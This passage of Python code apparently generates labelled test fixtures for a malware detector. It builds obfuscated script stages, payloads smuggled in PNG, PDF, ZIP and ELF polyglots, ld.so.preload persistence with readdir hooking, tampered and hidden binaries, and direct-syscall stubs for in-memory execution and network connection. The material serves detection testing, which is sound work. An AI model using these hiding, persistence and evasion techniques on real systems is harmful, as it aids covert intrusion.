    lua_nums = ",".join(str(b) for b in inner_lua.encode("utf-8"))
    lua_src = (
        "-- obfuscated lua stage\n"
        f"local _chunk = string.char({lua_nums})\n"
        "local _fn = load(_chunk)\n"
        "if _fn then _fn() end\n"
    ).encode("utf-8")

    if variant == "B":
        for lbl, blob in [("bash", bash_src), ("python", py_src), ("perl", perl_src), ("lua", lua_src)]:
            audit_variant_b_clean(blob, fid, lbl)

    a1 = write_artifact(out_dir, "files/d5_04a_obf_bash.sh", bash_src, executable=True)
    a2 = write_artifact(out_dir, "files/d5_04b_obf_python.py", py_src, executable=True)
    a3 = write_artifact(out_dir, "files/d5_04c_obf_perl.pl", perl_src, executable=True)
    a4 = write_artifact(out_dir, "files/d5_04d_obf_lua.lua", lua_src)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_obfuscation",
        label="positive",
        variant=variant,
        artifacts=[a1, a2, a3, a4],
        expected_exit_codes=[1],
        required_indicators=["SCRIPT_OBFUSCATED_RECONSTRUCTION", "SCRIPT_CRED_EXFIL"],
        expected_evidence={
            "languages": ["bash", "python", "perl", "lua"],
            "techniques": {
                "bash": ["var_slice", "rev", "IFS", "ansi_c_hex", "base64", "eval"],
                "python": ["chr_chain", "getattr_builtins", "zlib_b64", "exec"],
                "perl": ["pack_hex", "eval", "IO::Socket::INET"],
                "lua": ["string_char", "load", "os.execute", "socket"],
            },
        },
    )


# ---------------------------------------------------------------------------
# Sub-Matrix 5B: Polyglots & Overlays (D5-05 .. D5-08)
# ---------------------------------------------------------------------------

def gen_d5_05(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-05"
    rng = derive_rng(seed, fid, variant)
    payload = make_inert_capability_script(fid, variant, rng, min_len=700)

    # Subcase A: Valid PNG + appended ZIP polyglot (valid PNG AND valid ZIP)
    png_base = build_valid_png(rng, width=64, height=64, high_entropy_pixels=False)
    zip_tail = build_custom_zip(
        entries=[("stage_drop.sh", payload, zipfile.ZIP_DEFLATED)],
        base_offset=len(png_base),
    )
    polyglot = png_base + zip_tail
    # Verify zipfile opens it cleanly
    with zipfile.ZipFile(io.BytesIO(polyglot), "r") as zf:
        assert zf.testzip() is None
        assert zf.read("stage_drop.sh") == payload

    # Subcase B: Valid PNG with hidden payload inside compressed zTXt + private heAr chunk
    xor_key = rng.randint(1, 254)
    ztxt_blob = b"profile\x00\x00" + zlib.compress(base64.b64encode(payload), level=6)
    hear_blob = xor_repeating(payload, bytes([xor_key]))
    png_smuggle = build_valid_png(
        rng,
        width=64,
        height=64,
        high_entropy_pixels=False,
        extra_chunks=[(b"zTXt", ztxt_blob), (b"heAr", hear_blob)],
    )

    if variant == "B":
        audit_variant_b_clean(polyglot, fid, "png_zip_polyglot")
        audit_variant_b_clean(png_smuggle, fid, "png_chunk_smuggle")

    a1 = write_artifact(out_dir, "files/d5_05a_png_zip_polyglot.png", polyglot)
    a2 = write_artifact(out_dir, "files/d5_05b_png_chunk_smuggle.png", png_smuggle)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_polyglot",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=["POLYGLOT_PNG_ZIP_OVERLAY", "PNG_SUSPICIOUS_ANCILLARY_CHUNK"],
        expected_evidence={
            "png_zip_polyglot": {
                "png_iend_end_offset": len(png_base),
                "zip_overlay_bytes": len(zip_tail),
                "inner_entry": "stage_drop.sh",
            },
            "png_chunk_smuggle": {
                "chunks": ["zTXt", "heAr"],
                "hear_xor_key": xor_key,
            },
        },
    )


def gen_d5_06(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-06"
    rng = derive_rng(seed, fid, variant)
    payload = make_inert_capability_script(fid, variant, rng, min_len=700)

    # Subcase A: Valid PDF 1.7 with trailing overlay payload after %%EOF
    pdf_base = build_valid_pdf("Operational Architecture Memo - Section 1")
    overlay_zip = build_custom_zip(
        entries=[("trailer_stage.sh", payload, zipfile.ZIP_DEFLATED)],
        base_offset=len(pdf_base),
    )
    pdf_overlay = pdf_base + overlay_zip
    with zipfile.ZipFile(io.BytesIO(pdf_overlay), "r") as zf:
        assert zf.testzip() is None
        assert zf.read("trailer_stage.sh") == payload

    # Subcase B: Valid PDF 1.7 with /FlateDecode /EmbeddedFile stream
    pdf_embedded = build_valid_pdf(
        "Attached Diagnostic Worksheet",
        embedded_file=("diag_helper.sh", payload),
    )

    if variant == "B":
        audit_variant_b_clean(pdf_overlay, fid, "pdf_trailing_overlay")
        audit_variant_b_clean(pdf_embedded, fid, "pdf_embedded_flate")

    a1 = write_artifact(out_dir, "files/d5_06a_pdf_trailing_overlay.pdf", pdf_overlay)
    a2 = write_artifact(out_dir, "files/d5_06b_pdf_embedded_flate.pdf", pdf_embedded)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_polyglot",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=["PDF_TRAILING_OVERLAY_DETECTED", "PDF_EMBEDDED_FILE_STREAM"],
        expected_evidence={
            "pdf_trailing_overlay": {
                "eof_logical": len(pdf_base),
                "overlay_bytes": len(overlay_zip),
            },
            "pdf_embedded_flate": {
                "embedded_filename": "diag_helper.sh",
                "embedded_raw_size": len(payload),
            },
        },
    )


def gen_d5_07(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-07"
    rng = derive_rng(seed, fid, variant)
    payload = make_inert_capability_script(fid, variant, rng, min_len=700)

    # (a) Non-zero executable/script preamble before local file header
    preamble_script = payload
    if len(preamble_script) < 4096:
        preamble_script += b"# " + b"A" * (4096 - len(preamble_script) - 3) + b"\n"
    zip_a = build_custom_zip(
        entries=[("manifest.txt", b"status=ok\nversion=1.2\n", zipfile.ZIP_DEFLATED)],
        preamble=preamble_script,
    )
    with zipfile.ZipFile(io.BytesIO(zip_a), "r") as zf:
        assert zf.testzip() is None

    # (b) Hidden data in unreferenced inter-entry gap
    gap_payload = payload + b"\x00" * max(0, 4096 - len(payload))
    zip_b = build_custom_zip(
        entries=[
            ("alpha.txt", b"alpha record benign text\n", zipfile.ZIP_DEFLATED),
            ("omega.txt", b"omega record benign text\n", zipfile.ZIP_DEFLATED),
        ],
        inter_entry_gaps={1: gap_payload},
    )
    with zipfile.ZipFile(io.BytesIO(zip_b), "r") as zf:
        assert zf.testzip() is None
        assert zf.namelist() == ["alpha.txt", "omega.txt"]

    # (c) Duplicate-filename shadowing (`report.txt` benign + `report.txt` suspicious)
    benign_report = b"Quarterly Revenue Summary: All systems nominal.\n"
    zip_c = build_custom_zip(
        entries=[
            ("report.txt", benign_report, zipfile.ZIP_DEFLATED),
            ("report.txt", payload, zipfile.ZIP_DEFLATED),
        ],
    )
    with zipfile.ZipFile(io.BytesIO(zip_c), "r") as zf:
        infos = zf.infolist()
        assert len(infos) == 2 and infos[0].filename == "report.txt" and infos[1].filename == "report.txt"

    if variant == "B":
        audit_variant_b_clean(zip_a, fid, "zip_preamble")
        audit_variant_b_clean(zip_b, fid, "zip_gap")
        audit_variant_b_clean(zip_c, fid, "zip_dup")

    a1 = write_artifact(out_dir, "files/d5_07a_zip_preamble.zip", zip_a)
    a2 = write_artifact(out_dir, "files/d5_07b_zip_inter_entry_gap.zip", zip_b)
    a3 = write_artifact(out_dir, "files/d5_07c_zip_dup_shadow.zip", zip_c)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_polyglot",
        label="positive",
        variant=variant,
        artifacts=[a1, a2, a3],
        expected_exit_codes=[1],
        required_indicators=[
            "ZIP_NONZERO_PREAMBLE_POLYGLOT",
            "ZIP_UNREFERENCED_GAP_DATA",
            "ZIP_DUPLICATE_ENTRY_SHADOWING",
        ],
        expected_evidence={
            "preamble_size": len(preamble_script),
            "inter_entry_gap_size": len(gap_payload),
            "duplicate_filename": "report.txt",
        },
    )


def gen_d5_08(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-08"
    rng = derive_rng(seed, fid, variant)
    payload = make_inert_capability_script(fid, variant, rng, min_len=1024)

    base_c = "int main(void) { return 0; }\n"
    tmp_elf_path = out_dir / "files" / ".tmp_d5_08_base.elf"
    base_elf = compile_c_source(base_c, ["-O2", "-s", "-Wl,--build-id=sha1"], tmp_elf_path)
    tmp_elf_path.unlink()
    eof_logical = compute_elf64_eof_logical(base_elf)

    # Subcase A: 8 KiB trailing overlay appended past all sections/segments (hidden script + embedded ELF)
    embedded_mini_elf = base_elf[:512]  # ELF header + phdrs magic signature
    overlay_body = bytearray(payload)
    overlay_body.extend(b"\n# --- embedded binary stub ---\n")
    overlay_body.extend(embedded_mini_elf)
    if len(overlay_body) < 8192:
        overlay_body.extend(rng.randbytes(8192 - len(overlay_body)))
    overlay_8k = bytes(overlay_body[:8192])
    elf_overlay = base_elf + overlay_8k

    # Subcase B: Real compiled ELF + ZIP polyglot
    zip_tail = build_custom_zip(
        entries=[("payload_stage.sh", payload, zipfile.ZIP_DEFLATED)],
        base_offset=len(base_elf),
    )
    elf_zip = base_elf + zip_tail
    with zipfile.ZipFile(io.BytesIO(elf_zip), "r") as zf:
        assert zf.testzip() is None
        assert zf.read("payload_stage.sh") == payload

    if variant == "B":
        audit_variant_b_clean(elf_overlay, fid, "elf_overlay")
        audit_variant_b_clean(elf_zip, fid, "elf_zip_polyglot")

    a1 = write_artifact(out_dir, "files/d5_08a_elf_8k_overlay.elf", elf_overlay, executable=True)
    a2 = write_artifact(out_dir, "files/d5_08b_elf_zip_polyglot.elf", elf_zip, executable=True)

    # Execution safety audit: both compiled ELFs run cleanly and exit 0
    verify_elf_runs_inert(out_dir / a1["path"])
    verify_elf_runs_inert(out_dir / a2["path"])

    return make_fixture_record(
        fid=fid,
        domain="deep_file_polyglot",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=["ELF_OVERLAY_DATA_PRESENT", "POLYGLOT_ELF_ZIP"],
        expected_evidence={
            "elf_eof_logical": eof_logical,
            "overlay_size": len(overlay_8k),
            "zip_polyglot_size": len(zip_tail),
        },
    )


# ---------------------------------------------------------------------------
# Sub-Matrix 5C: Dynamic-Linker & Provenance Tampering (D5-09, D5-10, D5-17)
# ---------------------------------------------------------------------------

def gen_d5_09(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-09"
    rng = derive_rng(seed, fid, variant)
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    main_c = (
        f"{marker_decl}"
        "extern int ext_audit_noop(void);\n"
        "int main(int argc, char **argv) {\n"
        "  if (argc == 0x7fffffff && argv == 0) return ext_audit_noop();\n"
        "  return 0;\n"
        "}\n"
    )
    dummy_lib_c = "int ext_audit_noop(void) { return 0; }\n"

    with tempfile.TemporaryDirectory(prefix="hp_d509_") as td:
        tdir = Path(td)
        (tdir / "libext_audit.c").write_text(dummy_lib_c, encoding="utf-8")
        (tdir / "main.c").write_text(main_c, encoding="utf-8")
        so_path = tdir / "libext_audit.so"
        run_cmd(
            [
                "gcc",
                "-O2",
                "-shared",
                "-fPIC",
                "-Wl,-soname,libext_audit.so.1",
                "-Wl,--build-id=none",
                str(tdir / "libext_audit.c"),
                "-o",
                str(so_path),
            ],
            cwd=tdir,
        )

        # Subcase A: Insecure DT_RPATH (/tmp/.cache:/dev/shm) + unexpected DT_NEEDED
        out_a = tdir / "hijack_rpath.elf"
        run_cmd(
            [
                "gcc",
                "-O2",
                "-s",
                f"-ffile-prefix-map={tdir}=/src",
                "-Wl,--build-id=none",
                "-Wl,--no-as-needed",
                f"-L{tdir}",
                "-lext_audit",
                "-Wl,--disable-new-dtags",
                "-Wl,-rpath,/tmp/.cache:/dev/shm",
                str(tdir / "main.c"),
                "-o",
                str(out_a),
            ],
            cwd=tdir,
        )
        elf_a = out_a.read_bytes()

        # Subcase B: Insecure DT_RUNPATH + unexpected DT_NEEDED + non-standard PT_INTERP
        out_b = tdir / "hijack_interp.elf"
        run_cmd(
            [
                "gcc",
                "-O2",
                "-s",
                f"-ffile-prefix-map={tdir}=/src",
                "-Wl,--build-id=none",
                "-Wl,--no-as-needed",
                f"-L{tdir}",
                "-lext_audit",
                "-Wl,-rpath,/tmp/.cache:/var/tmp/.lib",
                "-Wl,--dynamic-linker=/tmp/ld-custom-x86-64.so.2",
                str(tdir / "main.c"),
                "-o",
                str(out_b),
            ],
            cwd=tdir,
        )
        elf_b = out_b.read_bytes()

    if variant == "B":
        audit_variant_b_clean(elf_a, fid, "rpath_needed")
        audit_variant_b_clean(elf_b, fid, "runpath_interp")

    a1 = write_artifact(out_dir, "files/d5_09a_patchelf_rpath_needed.elf", elf_a, executable=True)
    a2 = write_artifact(out_dir, "files/d5_09b_patchelf_interp_runpath.elf", elf_b, executable=True)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_linker_tamper",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=[
            "ELF_UNEXPECTED_DT_NEEDED",
            "ELF_INSECURE_RUNPATH_RPATH",
            "ELF_NONSTANDARD_PT_INTERP",
        ],
        expected_evidence={
            "unexpected_dt_needed": "libext_audit.so.1",
            "insecure_rpath": "/tmp/.cache:/dev/shm",
            "insecure_runpath": "/tmp/.cache:/var/tmp/.lib",
            "nonstandard_pt_interp": "/tmp/ld-custom-x86-64.so.2",
        },
    )


def gen_d5_10(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-10"
    _ = derive_rng(seed, fid, variant)
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    so_c = (
        "#define _GNU_SOURCE\n"
        "#include <dlfcn.h>\n"
        "#include <dirent.h>\n"
        "#include <stddef.h>\n"
        "#include <sys/syscall.h>\n"
        "#include <unistd.h>\n"
        f"{marker_decl}"
        "static volatile int inert_trigger = 0;\n"
        "static const char target_sym_a[] __attribute__((used)) = \"readdir\";\n"
        "static const char target_sym_b[] __attribute__((used)) = \"readdir64\";\n"
        "static const char target_sym_c[] __attribute__((used)) = \"getdents64\";\n"
        "__attribute__((constructor))\n"
        "static void preload_ctor_inert(void) {\n"
        "  if (inert_trigger == 0x7fffffff) {\n"
        "    void *orig_rd = dlsym(RTLD_NEXT, target_sym_a);\n"
        "    void *orig_rd64 = dlsym(RTLD_NEXT, target_sym_b);\n"
        "    if (orig_rd || orig_rd64) {\n"
        "      long r = syscall(SYS_getdents64, -1, NULL, 0);\n"
        "      (void)r;\n"
        "    }\n"
        "  }\n"
        "}\n"
        "int compat_probe_entry(void) { return 0; }\n"
    )
    root_rel = "files/d5_10_preload_root"
    preload_rel = f"{root_rel}/etc/ld.so.preload"
    so_rel = f"{root_rel}/usr/lib/x86_64-linux-gnu/libext_compat.so.1"

    preload_bytes = b"/usr/lib/x86_64-linux-gnu/libext_compat.so.1\n"
    so_bytes = compile_c_source(
        so_c,
        [
            "-O2",
            "-shared",
            "-fPIC",
            "-z",
            "execstack",
            "-Wl,-z,norelro",
            "-Wl,--build-id=none",
            "-ldl",
        ],
        out_dir / so_rel,
    )

    if variant == "B":
        audit_variant_b_clean(preload_bytes, fid, "ld.so.preload")
        audit_variant_b_clean(so_bytes, fid, "libext_compat.so.1")

    a1 = write_artifact(out_dir, preload_rel, preload_bytes)
    a2 = {
        "path": so_rel,
        "sha256": sha256_bytes(so_bytes),
        "size_bytes": len(so_bytes),
        "entropy": shannon_entropy(so_bytes),
    }

    return make_fixture_record(
        fid=fid,
        domain="deep_file_linker_tamper",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=[
            "PERSISTENCE_LD_SO_PRELOAD",
            "ELF_RTLD_NEXT_HOOK_PATTERN",
            "ELF_EXEC_STACK_OR_RELRO_DOWNGRADE",
        ],
        expected_evidence={
            "preload_file": preload_rel,
            "preload_target": "/usr/lib/x86_64-linux-gnu/libext_compat.so.1",
            "referenced_symbols": ["dlsym", "RTLD_NEXT", "readdir", "readdir64", "getdents64"],
            "pt_gnu_stack_flags": "RWE",
        },
    )


def gen_d5_17(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-17"
    _ = derive_rng(seed, fid, variant)
    root_rel = "files/d5_17_dpkg_rootfs"
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )

    # (a) Verified benign packaged binary: /usr/bin/clean_tool
    clean_c = (
        "#include <unistd.h>\n"
        "int main(void) {\n"
        "  static const char msg[] = \"clean_tool ok\\n\";\n"
        "  (void)write(1, msg, sizeof(msg) - 1);\n"
        "  return 0;\n"
        "}\n"
    )
    clean_rel = f"{root_rel}/usr/bin/clean_tool"
    clean_bytes = compile_c_source(
        clean_c, ["-O2", "-s", "-Wl,--build-id=sha1"], out_dir / clean_rel
    )
    clean_md5 = md5_bytes(clean_bytes)

    # (b) Tampered distro binary: /usr/bin/sys_check (md5sums records original clean version;
    #     on-disk file is replaced with modified binary containing dead-branch suspicious syscalls)
    orig_syscheck_c = (
        "#include <unistd.h>\n"
        "int main(void) {\n"
        "  static const char msg[] = \"sys_check v1\\n\";\n"
        "  (void)write(1, msg, sizeof(msg) - 1);\n"
        "  return 0;\n"
        "}\n"
    )
    tmp_orig = out_dir / root_rel / ".tmp_sys_check_orig"
    orig_syscheck_bytes = compile_c_source(
        orig_syscheck_c, ["-O2", "-s", "-Wl,--build-id=sha1"], tmp_orig
    )
    orig_syscheck_md5 = md5_bytes(orig_syscheck_bytes)
    tmp_orig.unlink()

    tampered_syscheck_c = (
        f"{marker_decl}"
        "static void __attribute__((noinline, used)) dead_tamper_caps(void) {\n"
        "  __asm__ volatile (\n"
        "    \"mov $319, %eax; xor %edi, %edi; xor %esi, %esi; syscall\\n\"\n"
        "    \"mov $41, %eax; mov $2, %edi; mov $1, %esi; xor %edx, %edx; syscall\\n\"\n"
        "    \"mov $42, %eax; syscall\\n\"\n"
        "  );\n"
        "}\n"
        "int main(int argc, char **argv) {\n"
        "  if (argc == 0x7fffffff && argv == 0) dead_tamper_caps();\n"
        "  return 0;\n"
        "}\n"
    )
    tampered_rel = f"{root_rel}/usr/bin/sys_check"
    tampered_bytes = compile_c_source(
        tampered_syscheck_c, ["-O2", "-s", "-Wl,--build-id=none"], out_dir / tampered_rel
    )
    tampered_md5 = md5_bytes(tampered_bytes)
    assert tampered_md5 != orig_syscheck_md5

    # (c) Unowned "ghost binary": /usr/sbin/.orphan_svc (absent from dpkg DB)
    ghost_c = (
        f"{marker_decl}"
        "static void __attribute__((noinline, used)) dead_ghost_caps(void) {\n"
        "  __asm__ volatile (\n"
        "    \"mov $319, %eax; syscall\\n\"\n"
        "    \"mov $322, %eax; syscall\\n\"\n"
        "    \"mov $41, %eax; syscall\\n\"\n"
        "    \"mov $42, %eax; syscall\\n\"\n"
        "  );\n"
        "}\n"
        "__asm__(\n"
        "  \".text\\n\"\n"
        "  \".globl _start\\n\"\n"
        "  \"_start:\\n\"\n"
        "  \"  mov (%rsp), %rdi\\n\"\n"
        "  \"  cmp $0x7fffffff, %rdi\\n\"\n"
        "  \"  jne .Lghost_exit\\n\"\n"
        "  \"  call dead_ghost_caps\\n\"\n"
        "  \".Lghost_exit:\\n\"\n"
        "  \"  mov $231, %eax\\n\"\n"
        "  \"  xor %edi, %edi\\n\"\n"
        "  \"  syscall\\n\"\n"
        ");\n"
    )
    ghost_rel = f"{root_rel}/usr/sbin/.orphan_svc"
    ghost_bytes = compile_c_source(
        ghost_c, ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=none"], out_dir / ghost_rel
    )

    # Verify all 3 binaries run safely and exit 0
    verify_elf_runs_inert(out_dir / clean_rel)
    verify_elf_runs_inert(out_dir / tampered_rel)
    verify_elf_runs_inert(out_dir / ghost_rel)

    # Build offline dpkg status, .list, and .md5sums
    status_txt = (
        "Package: coreutils-mock\n"
        "Status: install ok installed\n"
        "Priority: required\n"
        "Section: utils\n"
        "Architecture: amd64\n"
        "Version: 9.1-1ubuntu2\n"
        "Description: Mock core utility package\n"
        "\n"
        "Package: sysutils-mock\n"
        "Status: install ok installed\n"
        "Priority: important\n"
        "Section: admin\n"
        "Architecture: amd64\n"
        "Version: 2.4.0-1ubuntu1\n"
        "Description: Mock system check utility package\n"
        "\n"
    ).encode("utf-8")

    core_list = b"/.\n/usr\n/usr/bin\n/usr/bin/clean_tool\n"
    core_md5 = f"{clean_md5}  usr/bin/clean_tool\n".encode("ascii")

    sys_list = b"/.\n/usr\n/usr/bin\n/usr/bin/sys_check\n"
    sys_md5 = f"{orig_syscheck_md5}  usr/bin/sys_check\n".encode("ascii")

    if variant == "B":
        for lbl, blob in [
            ("clean_tool", clean_bytes),
            ("sys_check", tampered_bytes),
            ("orphan_svc", ghost_bytes),
            ("status", status_txt),
        ]:
            audit_variant_b_clean(blob, fid, lbl)

    arts = [
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/status", status_txt),
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/info/coreutils-mock.list", core_list),
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/info/coreutils-mock.md5sums", core_md5),
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/info/sysutils-mock.list", sys_list),
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/info/sysutils-mock.md5sums", sys_md5),
        {
            "path": clean_rel,
            "sha256": sha256_bytes(clean_bytes),
            "size_bytes": len(clean_bytes),
            "entropy": shannon_entropy(clean_bytes),
        },
        {
            "path": tampered_rel,
            "sha256": sha256_bytes(tampered_bytes),
            "size_bytes": len(tampered_bytes),
            "entropy": shannon_entropy(tampered_bytes),
        },
        {
            "path": ghost_rel,
            "sha256": sha256_bytes(ghost_bytes),
            "size_bytes": len(ghost_bytes),
            "entropy": shannon_entropy(ghost_bytes),
        },
    ]

    return make_fixture_record(
        fid=fid,
        domain="deep_file_provenance",
        label="positive",
        variant=variant,
        artifacts=arts,
        expected_exit_codes=[1],
        required_indicators=[
            "PROV_VERIFIED_PACKAGE",
            "PROV_TAMPERED_PACKAGE",
            "PROV_GHOST_SYSTEM_BINARY",
        ],
        expected_evidence={
            "rootfs_dir": root_rel,
            "verified_binary": {"path": "/usr/bin/clean_tool", "package": "coreutils-mock", "md5": clean_md5},
            "tampered_binary": {
                "path": "/usr/bin/sys_check",
                "package": "sysutils-mock",
                "expected_md5": orig_syscheck_md5,
                "actual_md5": tampered_md5,
            },
            "ghost_binary": {"path": "/usr/sbin/.orphan_svc", "package": None},
        },
    )


# ---------------------------------------------------------------------------
# Sub-Matrix 5D: Stripped Static Multi-Language & Direct Syscalls (D5-11..D5-16)
# ---------------------------------------------------------------------------

def gen_d5_11(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-11"
    _ = derive_rng(seed, fid, variant)
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    c_src = (
        f"{marker_decl}"
        "static const char memfd_name[] __attribute__((used)) = \"kworker_stage\";\n"
        "static void __attribute__((noinline, used)) dead_syscall_caps(void) {\n"
        "  __asm__ volatile (\n"
        "    \"mov $319, %eax\\n\"\n"
        "    \"lea memfd_name(%rip), %rdi\\n\"\n"
        "    \"mov $1, %esi\\n\"\n"
        "    \"syscall\\n\"\n"
        "    \"nop\\n\"\n"
        "    \"mov $322, %eax\\n\"\n"
        "    \"xor %edi, %edi\\n\"\n"
        "    \"xor %esi, %esi\\n\"\n"
        "    \"xor %edx, %edx\\n\"\n"
        "    \"mov $0x1000, %r8d\\n\"\n"
        "    \"syscall\\n\"\n"
        "    \"nop\\n\"\n"
        "    \"mov $41, %eax\\n\"\n"
        "    \"mov $2, %edi\\n\"\n"
        "    \"mov $1, %esi\\n\"\n"
        "    \"xor %edx, %edx\\n\"\n"
        "    \"syscall\\n\"\n"
        "    \"nop\\n\"\n"
        "    \"mov $42, %eax\\n\"\n"
        "    \"xor %edi, %edi\\n\"\n"
        "    \"xor %esi, %esi\\n\"\n"
        "    \"mov $16, %edx\\n\"\n"
        "    \"syscall\\n\"\n"
        "  );\n"
        "}\n"
        "__asm__(\n"
        "  \".text\\n\"\n"
        "  \".globl _start\\n\"\n"
        "  \".type _start, @function\\n\"\n"
        "  \"_start:\\n\"\n"
        "  \"  mov (%rsp), %rdi\\n\"\n"
        "  \"  cmp $0x7fffffff, %rdi\\n\"\n"
        "  \"  jne .Ld511_exit\\n\"\n"
        "  \"  call dead_syscall_caps\\n\"\n"
        "  \".Ld511_exit:\\n\"\n"
        "  \"  mov $231, %eax\\n\"\n"
        "  \"  xor %edi, %edi\\n\"\n"
        "  \"  syscall\\n\"\n"
        ");\n"
    )
    rel = "files/d5_11_static_stripped_c.elf"
    data = compile_c_source(
        c_src,
        ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=none"],
        out_dir / rel,
    )
    if variant == "B":
        audit_variant_b_clean(data, fid, "static_stripped_c")
    verify_elf_runs_inert(out_dir / rel)

    art = {"path": rel, "sha256": sha256_bytes(data), "size_bytes": len(data), "entropy": shannon_entropy(data)}
    return make_fixture_record(
        fid=fid,
        domain="deep_file_static_syscalls",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=["ELF_STATIC_STRIPPED", "STATIC_CAP_MEMEXEC", "CAP_NET_ACTIVE"],
        expected_evidence={
            "syscalls": [319, 322, 41, 42],
            "syscall_names": ["memfd_create", "execveat", "socket", "connect"],
            "stripped": True,
            "static": True,
        },
    )


def gen_d5_12(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-12"
    _ = derive_rng(seed, fid, variant)
    marker_section = (
        f'.section .rodata\n.asciz "{make_marker_token(fid).decode("ascii")}"\n'
        if variant == "A"
        else ""
    )
    asm_src = f"""
{marker_section}
.text
.globl _start
.type _start, @function
_start:
    mov (%rsp), %rdi
    cmp $0x7fffffff, %rdi
    je .Ldead_caps
    mov $231, %eax
    xor %edi, %edi
    syscall

.p2align 4
raw_sys:
    mov %edi, %eax
    syscall
    ret

.p2align 4
.Ldead_caps:
    # Arithmetic-folded memfd_create: 0x100 + 0x3f = 319
    mov $0x100, %eax
    add $0x3f, %eax
    xor %edi, %edi
    xor %esi, %esi
    syscall

    nop
    nop
    # Arithmetic-folded bpf: 0x140 ^ 1 = 321
    mov $0x140, %eax
    xor $1, %eax
    xor %edi, %edi
    xor %esi, %esi
    xor %edx, %edx
    syscall

    nop
    nop
    # Arithmetic-folded ptrace: 0x70 - 0x0b = 101
    mov $0x70, %eax
    sub $0x0b, %eax
    mov $16, %edi
    xor %esi, %esi
    xor %edx, %edx
    syscall

    nop
    nop
    # 1-hop syscall wrapper call: execveat = 322
    mov $322, %edi
    xor %esi, %esi
    xor %edx, %edx
    call raw_sys

    mov $231, %eax
    xor %edi, %edi
    syscall
"""
    rel = "files/d5_12_raw_asm_folded_wrapper.elf"
    data = assemble_asm_source(asm_src, out_dir / rel)
    if variant == "B":
        audit_variant_b_clean(data, fid, "raw_asm_elf")
    verify_elf_runs_inert(out_dir / rel)

    art = {"path": rel, "sha256": sha256_bytes(data), "size_bytes": len(data), "entropy": shannon_entropy(data)}
    return make_fixture_record(
        fid=fid,
        domain="deep_file_static_syscalls",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "ASM_DIRECT_SYSCALL_SEQUENCE",
            "STATIC_CAP_MEMEXEC",
            "STATIC_CAP_KERNSURF",
            "STATIC_CAP_PROCINJ",
        ],
        expected_evidence={
            "folded_syscalls": {"memfd_create": 319, "bpf": 321, "ptrace": 101},
            "wrapper_1hop_syscalls": {"execveat": 322},
            "size_bytes": len(data),
        },
    )


def gen_d5_13(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-13"
    _ = derive_rng(seed, fid, variant)
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    # Realistic stripped static Go-layout ELF with .gopclntab (\xf1\xff\xff\xff\x00\x00)
    # and .go.buildinfo (\xff Go buildinf:) + Go-style 1-hop syscall wrapper
    c_src = (
        f"{marker_decl}"
        "static const unsigned char go_pclntab[] __attribute__((section(\".gopclntab\"), used, aligned(8))) = {\n"
        "  0xf1, 0xff, 0xff, 0xff, 0x00, 0x00, 0x01, 0x08,\n"
        "  0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,\n"
        "  'r','u','n','t','i','m','e','.','m','a','i','n',0,\n"
        "  's','y','s','c','a','l','l','.','R','a','w','S','y','s','c','a','l','l',0,\n"
        "  'm','a','i','n','.','i','n','i','t','M','e','m','S','t','a','g','e',0,\n"
        "  'm','a','i','n','.','d','i','a','l','T','r','a','n','s','p','o','r','t',0\n"
        "};\n"
        "static const unsigned char go_buildinfo[] __attribute__((section(\".go.buildinfo\"), used, aligned(8))) = {\n"
        "  0xff, ' ', 'G', 'o', ' ', 'b', 'u', 'i', 'l', 'd', 'i', 'n', 'f', ':',\n"
        "  0x08, 0x02, 'g','o','1','.','2','2','.','5',0,\n"
        "  'p','a','t','h','\\t','e','x','a','m','p','l','e','.','i','n','v','a','l','i','d','/','n','e','t','a','g','e','n','t',0\n"
        "};\n"
        "__asm__(\n"
        "  \".text\\n\"\n"
        "  \".p2align 4\\n\"\n"
        "  \"go_raw_syscall:\\n\"\n"
        "  \"  mov %edi, %eax\\n\"\n"
